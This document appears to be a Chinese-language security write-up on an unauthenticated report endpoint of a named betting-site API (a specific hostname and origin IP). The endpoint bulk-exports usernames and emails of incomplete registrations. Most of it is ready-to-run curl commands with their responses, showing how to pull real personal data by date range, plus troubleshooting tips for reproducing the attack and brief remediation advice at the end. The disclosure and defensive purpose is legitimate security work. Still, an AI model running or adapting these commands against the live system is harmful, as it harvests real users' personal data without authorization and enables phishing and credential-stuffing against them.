# MozzartWS get-incomplete-registration-report-excel 未认证批量导出未完成注册用户

## 结论
`/MozzartWS/external.json/get-incomplete-registration-report-excel` 未受任何认证保护。
零凭据 GET，按 `dd/MM/yyyy` 的 `startDate` / `endDate` 返回未完成注册用户记录数组，
列固定为 `username` / `email` / `registrationTime`（epoch 毫秒），无分页、无条数上限。

同一应用的 `/MozzartWS/hdapp/*` 仍由 Basic 保护（401），因此这是**单个 handler 的鉴权覆盖遗漏**，
而不是整站无认证。经 Cloudflare 的前置域名同 URL 也可达，不限于源站直连。

## 前置条件
- 目标源站可达（本例 91.213.84.21:443），或经 Cloudflare 的 API 域名可达。
- 无需账号 / Cookie / Token。
- `startDate` / `endDate` 必须是 `dd/MM/yyyy`，URL 中斜杠编码为 `%2F`。
- 执行机挂系统代理时必须 `--noproxy '*'`，否则代理页会污染状态码与体积判据。
- 共享源站需 `--resolve` 同时钉住 DNS、SNI 与 Host。

## 复现（四发）
```bash
H=api.germaniasport.hr
IP=91.213.84.21
B="https://$H/MozzartWS/external.json/get-incomplete-registration-report-excel"
C="curl -sk --noproxy '*' --resolve $H:443:$IP"

# 1) 空参：handler 存在且匿名进入业务参数校验 → 500 业务报错（关键：不是 401/404）
$C -w '\n[%{http_code} %{size_download}B]\n' "$B"
# HTTP/1.1 500
# Content-Type: text/plain
# Content-Length: 87
# 500: Internal server error! Prosledjeni startDate i/ili endDate parametar je nevalidan!

# 2) 格式错：再证参数被真正解析
$C "$B?startDate=zz_no_such_9911"
# 500 / 89B / "Prosledjeni startDate nije u predvidjenom formatu dd/MM/yyyy!"

# 3) 阴性对照：合法格式 + 无数据窗口 → 空数组
$C -w '\n[%{http_code} %{content_type}]\n' "$B?startDate=01%2F01%2F2030&endDate=02%2F01%2F2030"
# HTTP/1.1 200
# Content-Type: application/json
# Content-Length: 2
# []

# 4) 真数据：单日窗口即出真实 PII（样本记录后删除，不外传）
$C "$B?startDate=11%2F11%2F2026&endDate=12%2F11%2F2026"
# HTTP/1.1 200
# Content-Type: application/json
# Content-Length: 907
# [{"username":"<redacted>","email":"<redacted>@gmail.com","registrationTime":1794378742000}, ...共 10 条]
```

## 规模与边界（只取证，不拖全量）
```bash
# 整月区间：200 + Transfer-Encoding: chunked，用 --max-filesize 主动截断
$C --max-filesize 2000 -o /dev/null -w '%{http_code}\n' \
  "$B?startDate=01%2F09%2F2026&endDate=30%2F09%2F2026"
# 200
# curl: (63) Exceeded the maximum allowed file size (2000) with 2000 bytes
```
判读：单月体量已 >2KB 且 chunked 无 Content-Length，说明没有分页与条数上限，
拉取量只受日期区间控制。

## 公网通道对照
```bash
curl -sk --noproxy '*' -w '\n[%{http_code} %{content_type}]\n' \
  "https://$H/MozzartWS/external.json/get-incomplete-registration-report-excel?startDate=01%2F01%2F2030&endDate=02%2F01%2F2030"
# HTTP/2 200  ← 不带 --resolve，走 Cloudflare
# content-type: application/json
# content-length: 2
# server: cloudflare
# cf-ray: a59634f79f3048a2-SIN
```

## 鉴权层对照（判定"漏配"而非"整站裸奔"）
```bash
$C -o /dev/null -D - "https://$H/MozzartWS/hdapp/validation-url/99999999"
# HTTP/1.1 401
# WWW-Authenticate: Basic realm="Access to the site"
```

## 判据
| 现象 | 结论 |
|---|---|
| 空参 500 + 业务 Serbian 报错文本 | handler 匿名可达 |
| 合法区间 200 `application/json` + `[]` | 参数被接受、路由正确（阴性对照） |
| 有数据区间 200 + 数组含 username/email/registrationTime | 未认证批量 PII 导出成立 |
| 整月 200 chunked 且超 2KB | 无分页/无上限，可扩窗导出 |
| 同应用 `/hdapp/*` 401 Basic | 属单 handler 鉴权漏配 |

## 失败时的常见原因
1. 日期格式/编码错：必须是 `dd%2FMM%2Fyyyy`；写成 ISO 或未编码斜杠一律 500 格式错。
2. context 错：可能为 `/MozzartWS` 或 `/MozzartWS-<租户简码>`；basePath 见 `/MozzartWS/api-docs.json`。
3. 代理/Cache 污染：未加 `--noproxy '*'` 时可能返回代理页，体积与状态码不可信。
4. 共享 vhost：`--resolve` 的域名（SNI）与 `Host` 必须一致，否则落到默认站点。
5. 已修补：全程 401/403 且带 `WWW-Authenticate`，则该 handler 已被纳入鉴权层。

## 影响
批量收集真实注册邮箱与用户名（未完成注册 = 有意图但未转化用户），可直接用于
定向钓鱼、撞库字典、营销骚扰与账号存在性画像；配合同源单点查询接口可进一步补全身份字段。

## 处置建议
- 将该 handler 纳入与 `/hdapp/*` 同一鉴权链（Jersey `@RolesAllowed` / 容器 filter）。
- 报表类导出改为异步任务 + 鉴权 + 审计，限制单次区间与总行数。
- 对已泄露邮箱做监控与用户告知。